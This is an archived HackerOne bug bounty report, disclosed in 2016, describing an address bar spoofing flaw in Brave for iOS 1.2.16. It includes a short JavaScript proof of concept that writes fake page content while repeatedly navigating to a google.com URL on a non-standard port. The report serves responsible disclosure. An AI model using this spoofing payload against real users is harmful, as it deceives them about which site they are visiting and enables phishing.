---
title: "[ios] Address bar spoofing in Brave for iOS"
type: raw-vuln-report
source: hackerone
program: brave
platform_id: "176929"
url: https://hackerone.com/reports/176929
severity: low
state: closed
published: 2016-10-25
submitted: 2016-10-20
fetched_at: 2026-11-04
immutable: true
---

# [ios] Address bar spoofing in Brave for iOS

## Report Details
- **Report ID**: 176929
- **URL**: https://hackerone.com/reports/176929
- **State**: Closed
- **Severity**: low
- **Submitted**: 2016-10-20T00:40:35.997Z
- **Disclosed**: 2016-10-25T21:40:42.621Z

## Reporter
- **Username**: ibram
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: brave

## Vulnerability Information
Hey

## Summary:
I've found an address bar spoofing vulnerability in the latest version of Brave for iOS.

## Products affected: 
Brave for iOS 1.2.16

*(Android maybe?)*

## PoC:
```html
<script>
  var spoof = function(){
      document.write("<h1>This is not Google</h1>");
      document.location = "https://google.com:1234";
      setInterval(function(){document.location="https://google.com:1234";},9800);
  };
</script>

<input type="button" value="Spoof" onclick="spoof();" />
```

## Supporting Material/References:
{F128949}

Regards,
Ibram

## Attachments
- IMG_3820.PNG
